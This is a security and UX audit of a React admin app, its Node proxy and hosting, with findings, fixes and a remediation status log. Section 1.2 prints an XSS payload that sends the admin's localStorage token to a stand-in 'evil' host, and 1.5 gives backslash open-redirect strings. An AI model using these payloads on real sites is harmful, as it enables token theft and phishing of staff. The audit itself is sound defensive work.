# Crispr Pilot React App — Security & UX Audit

Date: 2026-10-20 · Branch audited: `draft-react` · Scope: `src/` (React 19 + Vite SPA), the Node proxy in the same repo, and the host the app ships on.

Severity: **Critical** (exploitable now, high impact) · **High** · **Medium** · **Low** · **Info**.

---

## Part 1 — Security findings

### 1.1 Critical — Live admin tokens are committed to a public repo and served by the production host

- `setup-token.js:19` and `:22` contain a *production* and a *development* admin `X-Access-Token` in plain text.
- `verify-token.html:109` embeds the same production token as `EXPECTED_TOKEN`.
- Both files are tracked on `draft-react`, which is pushed to `github.com/CrisprLearning/crisprPilot`. The GitHub API reports that repository as **public** (`"private": false`).
- `https://pilot.crisprlearning.com/` serves both files right now (`/setup-token.js` → 200, `/verify-token.html` → 200, token present in the body). `origin/main` does not contain them, so Pages is evidently publishing `draft-react`.
- `controllers/old/smart-orders.js:969`, `controllers/old/dinein.js:556` carry further token literals; `old/feedback.html:39` has a Firebase API key.

**Impact:** anyone can read a long-lived admin token and call the API as an admin.

**Fix, in this order:**
1. Revoke/rotate both tokens on the API side today. Treat them as burned whether or not they still work.
2. Delete `setup-token.js`, `verify-token.html`, `controllers/old/` and `old/` from the branch and purge them from history (`git filter-repo --invert-paths --path setup-token.js …`), then force-push. Deleting the file alone leaves the token in git history.
3. Add secret scanning to CI (`gitleaks` action, or GitHub secret scanning with push protection).
4. Decide what GitHub Pages publishes. Today it serves the raw repo root (34 legacy HTML files, `controllers/`, `node_modules`-adjacent files). Publish only `dist-react/` (via a `gh-pages` branch or a Pages workflow with `path: dist-react`).

### 1.2 High — Stored XSS in the Leads "Export PDF" print window

`src/pages/LeadsManagementPage.jsx:505-517` and the meta line at `:531` interpolate lead fields (`name`, `phone`, `source`, `associate`, `interest`, `status`, `preferredTimeSlot`, `preferredComm`, associate filter name) with **no escaping**, then `document.write` the string into a window opened from the app's origin (`:537-538`). `window.open('', '_blank')` is same-origin, so injected script runs with full access to the admin's localStorage token. Leads come from WhatsApp, website and social-media forms (`LEADS_API_CONTRACT.md:54`), so the attacker needs no account: a lead named `<img src=x onerror="fetch('https://evil/?t='+localStorage.crisprPilotAdminToken)">` fires the moment any staff member exports leads.

Every other print/export page (`OrdersPage`, `PaymentsPage`, `CommerceReportsPage`, `ExamAttemptReportPage`, `QuizAttemptReportPage`, `OfflineAttendancePage`) already escapes via a local `esc()`. Apply the same here, and consolidate the seven copies into one `src/lib/html.js` with `escapeHtml()` + `openPrintWindow(html)`.

### 1.3 High — Stored XSS in the ID-card generator (student-submitted data)

`src/lib/icardTemplate.js:98-103` `renderTemplate()` substitutes `{{PLACEHOLDER}}` values as raw `String(v)`. The values come from `/admin/people/candidate/profile-from-forms` (`src/lib/icardApi.js`), i.e. data students type into forms, mapped at `IcardGeneratorPage.jsx:149-174`. Photo values land inside `src="…"` so `x" onerror="…` breaks out. The result is rendered in the admin DOM via `dangerouslySetInnerHTML` (`IcardGeneratorPage.jsx:1455`) and again through `buildPrintDocument` → `document.write` (`:188-195`). The template files themselves are static under `public/templates`, so only the values need escaping. An `attr()` escaper already exists at `icardTemplate.js:~200` but is not applied. Escape text values with `escapeHtml` and attribute values with `attr()` inside `renderTemplate`, and only allow `http(s):`/`data:image` for image placeholders.

### 1.4 High — The Bunny proxy server has no authentication and serves the whole repo

`bunny-proxy-server.js`: `ADMIN_TOKEN` from `.env` is never read or checked; `app.use(cors())` (`:18`) allows any origin; `express.static(__dirname)` (`:20`) serves the repository root including `setup-token.js`, `verify-token.html` and `uploads/`; `multer({ dest: 'uploads/' })` (`:15`) has no size limit or file filter; `app.listen(PORT)` binds every interface. Anyone who can reach the port can list, upload, rename and delete videos with the server's Bunny key and rewrite `data/*.json`. Fix: require `X-Admin-Token` (timing-safe compare) on every `/api/*` route, set `cors({ origin: [allowedOrigins] })`, serve only `dist-react`, add `limits: { fileSize }` + `fileFilter`, and upgrade multer to 2.x (the 1.x line has four open DoS CVEs).

### 1.5 Medium — Open redirect after login via `?next=`

`src/pages/LoginPage.jsx:16-19` rejects only `//…`. `/\evil.com` passes and `window.location.assign('/\\evil.com')` resolves to `https://evil.com/` (verified with Node's URL parser). A phishing link `…/login?next=/%5Cevil.com` lands the admin on an attacker page right after they type their password. The same backslash bug is in react-router 7.14.0's `useNavigate` (flagged by `npm audit`). Fix:

```js
function resolveNextPath() {
  const next = new URLSearchParams(location.search).get('next') || '';
  try {
    const u = new URL(next, window.location.origin);
    if (u.origin === window.location.origin && u.pathname !== '/login') return u.pathname + u.search;
  } catch {}
  return defaultProtectedRoute;
}
```

### 1.6 Medium — Session token in `localStorage`, no expiry or idle logout, and printed on a public page

- `src/lib/auth.js` keeps the token in `localStorage`, so every XSS above becomes a silent account takeover. The better model is an **HttpOnly, SameSite=Lax cookie issued by the API** (needs Laravel changes). Until then: add an idle timeout (30 min → `clearToken()` + `/login`), and have the API issue short-lived tokens.
- `VerifyTokenPage.jsx:23` prints the full token in a `<pre>`, on a public route (`/verify-token`, `protected: false` in `legacyScreens.js`, present in the production bundle). Gate it behind `import.meta.env.DEV` or delete it.
- `MentorSessionsPage.jsx:40-45` passes the admin token to the meeting-room app as `?t=<token>` in the URL. It ends up in browser history, server logs and analytics. Hand it over via `postMessage` after the window loads, or have the API mint a one-time room code.
- Sign-out (`LoginPage.jsx:76-78`, `auth.js clearToken`) clears `vp_user`/`vp_prefs` but leaves `selectedStudent` (full student record), `crisprPilotPaymentsDemo.v1` (staff-entered names, phones, amounts), `reportExamData`, `examDrafts` etc. in localStorage on shared machines. Clear every app key on logout (prefix them `cp:` and wipe by prefix).

### 1.7 Medium — No security headers on the production host

`curl -I https://pilot.crisprlearning.com/` returns no `Content-Security-Policy`, `Strict-Transport-Security`, `frame-ancestors`, `X-Content-Type-Options` or `Referrer-Policy`. GitHub Pages cannot set headers. Either front the site with Cloudflare (free tier adds headers and HSTS), or at minimum add to `app.html`:

```html
<meta name="referrer" content="strict-origin-when-cross-origin">
<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob: https:; connect-src 'self' https://crisprtech.app https://*.b-cdn.net; frame-src 'self' blob:; object-src 'none'; base-uri 'self'">
```

(`script-src 'self'` becomes possible once 1.8 is done.)

### 1.8 Medium — Third-party scripts injected at runtime without integrity, one with a known RCE

`src/pages/PracticeQuestionsPage.jsx:349-360` injects `<script>` tags for pdf.js **3.11.174** (cdnjs) and `tesseract.js@4` (jsDelivr, floating major) with no `integrity=`. pdf.js < 4.2.67 has **CVE-2024-4367** (arbitrary JS from a crafted PDF), and the PDF here is user-supplied. Fix: `npm i pdfjs-dist tesseract.js`, `import()` them so Vite code-splits them, and set `isEvalSupported: false` on `getDocument`.

### 1.9 Medium — Rich-text release notes rendered as raw HTML without sanitising

`src/pages/MobileAppSettingsPage.jsx:1346` renders `viewRelease.summary` with `dangerouslySetInnerHTML`; the value is `contentEditable` `innerHTML` from `RichTextEditor` (`:125-190`), including `execCommand('createLink', url)` with any URL. Today releases are local state only (self-XSS), but the page is clearly headed for an API, at which point this becomes stored XSS against every admin. There is no sanitiser in `package.json` (DOMPurify is present only inside the jsPDF chunk). Add `dompurify` and sanitise on save and on render with an allow-list (`b,strong,i,em,u,ul,ol,li,a,p,br`; `href` must start with `http`).

### 1.10 Low — Dependency vulnerabilities

`npm audit --omit=dev`: 8 vulnerabilities (1 critical `proxy-addr`, high: `react-router` 7.14.0, `axios` 1.15.0, `form-data`; moderate: `qs`, `follow-redirects`; low: `body-parser`). All fix with `npm audit fix`. The `react-router` advisory is the backslash open-redirect in 1.5.

### 1.11 Low — Smaller items

- `window.open(apiValue)` with no scheme check: `CatalogPage.jsx:405`, `CourseManagementPage.jsx:582`, `MentorSessionsPage.jsx:425`. React blocks `javascript:` in `href`, but not in `window.open`. Allow only `https:`.
- `icardTemplate.js:50-53` sends student IDs to `api.qrserver.com` for every card preview/print. Use the `qrcode` package locally.
- `FormsPage.jsx:634,1004`: per-recipient form secrets travel in query strings (history, logs, Referer). Move to a URL fragment or a one-time exchange.
- `bunnyStorageApi.js` accepts `image/*`, so SVG (which can carry script) goes to the CDN. Strip or block SVG.
- `SupportPage.jsx:311,653,668,685`, `PracticeQuestionsPage.jsx:260` `console.error(err)` on axios errors prints `config.headers`, i.e. the token, to the console.
- `src/App.jsx:69-116`: `ProtectedRoute`/`SuperAdminRoute` deliberately **allow through** before `/me` resolves, `/digital-signage`, `/mobile-app-settings`, `/forms` and `/branding-stage` have no `viewPermission`, and `normalizeUser()` defaults an unknown role to `super_admin`. All of this is fine only because the API must enforce permissions on every admin endpoint. Confirm that it does; the UI must never be the last line of defence. Also `setFlash()` is called during render at `App.jsx:85,111` (side effect in render).

### 1.12 Info — Already done well

- `src/lib/api.js`: single axios instance, token via interceptor, one error shape, global 401 → logout.
- `LoginPage.jsx`: neutral OTP messaging (no account enumeration), reset token kept in React state only, correct `autoComplete` hints, password bounds match the API.
- `.env` is git-ignored and was never committed on any branch; no Bunny keys or storage passwords in `src/`.
- No `eval`, no `postMessage` listeners, only 9 `console.*` calls in `src/`; every `target="_blank"` carries `rel="noreferrer"`.
- Six of seven print/export pages escape their output; client-side upload size/type checks exist.

### 1.13 Medium — Every "production" build was a development build (fixed)

`.env` sets `NODE_ENV=development` for the Node proxy, and Vite honours `NODE_ENV` from `.env` files. So `vite build` produced a **development** bundle: React's dev JSX runtime, 15,081 embedded `fileName:"/Users/…"` source paths from the developer's machine, no production fast paths, and a 4.1 MB `main-*.js`. Fixed by making the build script run `NODE_ENV=production vite build`; the same build is now 2.1 MB (521 KB gzip) with no dev markers. Longer term, move `NODE_ENV` out of `.env` (the proxy does not read it).

---

## Part 2 — UX, robustness and front-end best practices

Ordered by impact. Counts are from grep and are approximate.

### 2.1 One 4 MB bundle, no code splitting (biggest performance win)

`src/App.jsx:1-66` imports all ~60 pages eagerly; there is no `React.lazy`/`Suspense`. The build is `main-*.js` **4.1 MB raw (~655 KB gzip)** plus `main-*.css` 1.07 MB (`app.css` is 19,619 lines), and `app.html` loads all of it before the login page paints. Fix: `const OrdersPage = lazy(() => import('./pages/OrdersPage'))` for every page, one `<Suspense fallback={<PageSkeleton/>}>` around `<Routes>`, and move the heavy libs (`jspdf`, `html2canvas`, `pdf-lib`, pdf.js, tesseract) behind `import()` at the point of use. Expect the first load to drop to roughly a tenth.

### 2.2 No error boundary: a render error gives a blank white screen

No `componentDidCatch`/`getDerivedStateFromError`/`errorElement` anywhere. Add one `ErrorBoundary` around `<Routes>` (and ideally per page) that shows "Something went wrong" with a Reload button and reports to your logger. Consider `createBrowserRouter` so you also get route-level `errorElement` and `useBlocker` (see 2.6).

### 2.3 Seventeen pages still show demo data behind fake loading timers

15 pages flip `isLoading` with a `setTimeout` of ~700 ms (`OrdersPage.jsx:153`, `PaymentsPage.jsx:81`, `QuizListingPage.jsx:137`, `CatalogPage.jsx:32`, `MobileAppSettingsPage.jsx:200`, …) and 15 pages import `src/data/*Demo.js` with no API module at all (CommerceReports, QuizListing, CourseManagement, ExamCreationWizard, WebContentManager, CandidateDetail, Catalog, ExamAttemptReport, CourseView, ExamListing, TestSeriesList, BunnyAdmin, VideoContent, QuestionBank, QuizAttemptReport), plus Orders/Payments via `paymentsStore`. `ClassNotesPage.jsx:415-440` silently swaps in demo rows on a network error, which will mislead real users. Until each page is wired, put a visible "Demo data" banner on them and never fall back to demo data on error.

### 2.4 Shared modal, toast and confirm primitives

- **Toasts:** 49 files each declare `const [toasts, setToasts] = useState([])` with their own `showToast` and timers (4000/4500/5000 ms, errors auto-dismiss too), and Layout renders a second `.toast-region` so stacks overlap. Add a `ToastProvider` + `useToast()` hook; errors should persist until dismissed.
- **Modals:** ~49 pages hand-roll `crispr-modal`/`legacy-modal`. Only 13 handle Escape; none trap focus or return focus to the trigger; 145 close buttons, 2 with `aria-label`. `DialogHost` (`confirmDialog`/`alertDialog`/`promptDialog`) is good and already used in 13 pages, but ~11 pages still build their own confirm modals. Build one `<Modal>` component (focus trap, Escape, focus return, `aria-labelledby`, labelled close) and migrate.
- **Destructive actions without confirmation:** `LiveClassActivityPlannerPage.jsx:170` (delete activity), `LiveClassSchedulerPage.jsx:340` (cancel class), `MessengerPage.jsx:673` (revoke campaign), `LocationsPage.jsx:223,291`, `SchedulesPage.jsx:551` (`deleteEvent`), `ExamCreationWizardPage.jsx:595`. Route them through `confirmDialog({ danger: true })`.

### 2.5 List fetches: stale responses, missing retry

`AbortController` is used once (`SpotlightSearch.jsx:152`). Main list loads in `ClassNotesPage.jsx:399-449` (two effects can double-fetch out of order), `SchedulesListPage.jsx:119`, SyllabusPage, SurveyDashboardPage, LocationsPage, LandingPage and LiveClassActivityPlannerPage have no stale-response guard, so a fast filter change can show the previous filter's results. `SupportPage.jsx:222` and `LeadsManagementPage.jsx:220` show the right pattern (`signal.cancelled`). Only 4 pages offer a Retry button on error; most show a toast and an empty table. Standardise on a small `useQuery`-style hook (or adopt TanStack Query), which gives cancellation, retry, caching and loading/error state for free.

### 2.6 Forms: unsaved changes and double submit

`beforeunload` is wired in only `SyllabusPage.jsx:389` and `PermissionsMatrixTab.jsx:144`; in-app navigation away from a dirty form is unprotected everywhere (needs `useBlocker`, which needs a data router). 69 of 360 `disabled={}` usages guard a pending state, under six different names (`submitting`, `saving`, `isSaving`, `busy`, …); only one handler has an explicit `if (saving) return`. Add a `useFormSubmit` helper that disables, guards re-entry and surfaces field errors from `apiFieldErrors()`.

### 2.7 Accessibility

- 1,322 `<button>`s, 73 `aria-label`s; 33 icon-only buttons with neither label nor title (e.g. `PaymentsPage.jsx:441`).
- 85 sortable `<th onClick>` are not keyboard reachable and have no `aria-sort`; ~48 `div/span/tr` with `onClick` have no `role`/`tabIndex` (e.g. row click `PaymentsPage.jsx:256`).
- `app.css` has 40 `outline: none` rules against 14 `:focus-visible` rules, so keyboard users lose the focus ring.
- `aria-live` appears twice; no skip link; `SpotlightSearch` lacks combobox/listbox ARIA.
- Good: `DialogHost` sets `role`, `aria-modal`, `aria-labelledby` and initial focus; `prefers-reduced-motion` is honoured in branding and a few places.

### 2.8 Navigation polish

- No `document.title` anywhere: every tab reads "VegaPilot React Migration" (`app.html:6`). Set it from `currentScreen.title` in `Layout`.
- No 404 page: `path="*"` silently redirects to landing. Show a "Page not found" with a link instead, so typos are visible.
- Cmd/Ctrl+K spotlight works only inside `Layout`; Escape closes it only while the input is focused.
- Table headers do not stick (`position: sticky` twice in 19k lines of CSS); add it to the shared `dataTable.css`.
- Responsive breakpoints are scattered (1100 ×11, 900 ×7, 640 ×5, 768 ×3, 860, 1024, 992, 960, 820) plus 36 inline `<style>` blocks in JSX. Pick three tokens (e.g. 640/900/1100) and put them in one place.

### 2.9 Code health that affects users indirectly

- Largest files: `DigitalSignagePage.jsx` 3,303 lines, `SchedulesPage.jsx` 3,279, `BatchManagementPage.jsx` 2,139, `OfflineAttendancePage.jsx` 2,081, `CourseManagementPage.jsx` 1,990. Split by feature so bugs stay local and code-splitting is effective.
- 2,794 inline `style={{…}}` objects in pages, `React.memo` 0, 33 `<img>` of which 0 have `width/height` (layout shift) and 2 have `loading="lazy"`.
- Duplicated helpers: `fmtDate` ×11, `formatDateTime` ×9, `formatDate` ×8, `esc` ×7, `formatDateLabel` ×5, with mixed locales (`en-IN` ×24, `en-GB` ×4, `en-US` ×2, none ×7). One `src/lib/format.js` fixes inconsistent dates across screens.
- Stale comment at `Layout.jsx:200` ("Temporarily expose Roles & Permissions to every signed-in user") no longer matches the code, which does gate it. Delete the comment.

---

## Part 3 — Prioritised action plan

| # | Action | Effort | Closes |
|---|---|---|---|
| 1 | Rotate the two admin tokens; purge `setup-token.js`, `verify-token.html`, `old/`, `controllers/old/` from git history; publish only `dist-react` on Pages | hours | 1.1 |
| 2 | Escape values in Leads export and `renderTemplate`; one shared `escapeHtml`/`openPrintWindow` | 1–2 h | 1.2, 1.3 |
| 3 | Fix `resolveNextPath` with `new URL()` origin check; `npm audit fix` | 30 min | 1.5, 1.10 |
| 4 | Add auth + CORS allow-list + static dir + multer limits to `bunny-proxy-server.js` | 2 h | 1.4 |
| 5 | Remove `/verify-token` from prod; idle logout; clear all app keys on logout; stop passing the token in the room URL | half day | 1.6 |
| 6 | Bundle pdf.js/tesseract via npm, `isEvalSupported:false`; add CSP + referrer meta (or Cloudflare headers) | half day | 1.7, 1.8 |
| 7 | DOMPurify on release notes; `https:` allow-list on `window.open`; local QR generation | 2 h | 1.9, 1.11 |
| 8 | `React.lazy` every page + `Suspense` skeleton; `import()` heavy libs; one `ErrorBoundary` | half day | 2.1, 2.2 |
| 9 | `ToastProvider`, shared `<Modal>`, migrate confirms to `confirmDialog` | 1–2 days | 2.4 |
| 10 | Fetch hook (or TanStack Query) with cancel/retry; `document.title`; 404 page; `useBlocker` for dirty forms (needs `createBrowserRouter`) | 2–3 days | 2.5, 2.6, 2.8 |
| 11 | "Demo data" banners now; wire remaining 17 pages to the API over time | ongoing | 2.3 |
| 12 | Accessibility pass: labels on icon buttons, keyboard-sortable headers, restore focus rings | 1–2 days | 2.7 |

---

## Part 4 — Status (2026-10-21)

Applied in this working tree, build verified (`npm run build:web`), not committed:

| Finding | Change |
|---|---|
| 1.2 Leads export XSS | `src/lib/html.js` (new `escapeHtml`, `isUnsafeUrl`); every interpolated value in `LeadsManagementPage.jsx` `handleExportPDF` is escaped |
| 1.3 ID-card XSS | `icardTemplate.js` `renderTemplate()` escapes all values and drops `javascript:`-style URLs; only `buildQrImageTag()` output (wrapped with `trustedHtml()`) is inserted raw |
| 1.5 Open redirect | `LoginPage.jsx` `resolveNextPath()` parses with `new URL()` and requires a same-origin, non-login path. `/\evil.com`, `//evil.com`, absolute URLs and `javascript:` now fall back to `/landing` |
| 1.6 `/verify-token` in prod | `App.jsx` lazy-loads the page only when `import.meta.env.DEV`; the production build emits no chunk for it |
| 1.10 Dependencies | `npm audit fix` + a `qs` override: 0 runtime vulnerabilities. Dev-only advisories (`@babel/core`, `brace-expansion`, `baseline-browser-mapping`) need `npm audit fix --force`, i.e. major upgrades, and are left for a separate pass |
| 1.13 Dev build shipped | `build:web` now forces `NODE_ENV=production` |

Round two (2026-10-21):

| Finding | Change |
|---|---|
| 1.4 Proxy server | `bunny-proxy-server.js`: every `/api` route requires `X-Admin-Token` (timing-safe compare against `ADMIN_TOKEN`, which is now mandatory; the only exemption is `GET /api/bunny/stream`, loaded by `<video>` tags). CORS is an allow-list (`ALLOWED_ORIGINS`, default: Vite dev + itself). The repo root is no longer served: only the three admin pages, `assets/` and top-level `controllers/*.js`. Uploads are video-only, capped by `MAX_UPLOAD_MB` (default 2048). Binds `127.0.0.1` unless `HOST` is set. `/health` no longer reveals the library id. The legacy Angular controllers ask for the token once and send the header. |
| 1.7 Headers | `vite.config.js` injects a `Content-Security-Policy` meta (`script-src 'self'`, no inline scripts; styles, fonts, images, media, API, CDN and workers allow-listed) into `app.html` at build time, and `referrer: strict-origin-when-cross-origin` into all three entry pages. `frame-ancestors` still needs a real header (CDN/proxy). |
| 1.8 CDN scripts | `src/lib/pdfOcr.js`: pdf.js 6.4 and Tesseract.js 7 are npm dependencies, loaded on demand, with same-origin worker files emitted by Vite; `isEvalSupported: false`. The OCR worker still fetches its WASM core and language data from Tesseract's pinned CDN paths (6.7 MB; not vendored). |
| 1.9 Release notes | DOMPurify (allow-list: `p br b strong i em u ul ol li a[href=https?]`, links forced to `rel="noopener noreferrer"`) on load, save and render; the link tool refuses non-http(s) URLs. |

Verified in a production preview: login page renders with the CSP active and no violations; pdf.js parses a PDF through its bundled worker; OCR of a canvas returns the right text in ~4 s; the proxy answers 401 without the token, 403 to a foreign origin preflight, 404 for `/setup-token.js`, `/.env` and `controllers/old/`, and rejects a non-video upload.

Still open and most urgent: **1.1** (rotate the leaked tokens, purge the files from history, publish only `dist-react`), **1.4** (proxy server auth), and the remaining Medium items.
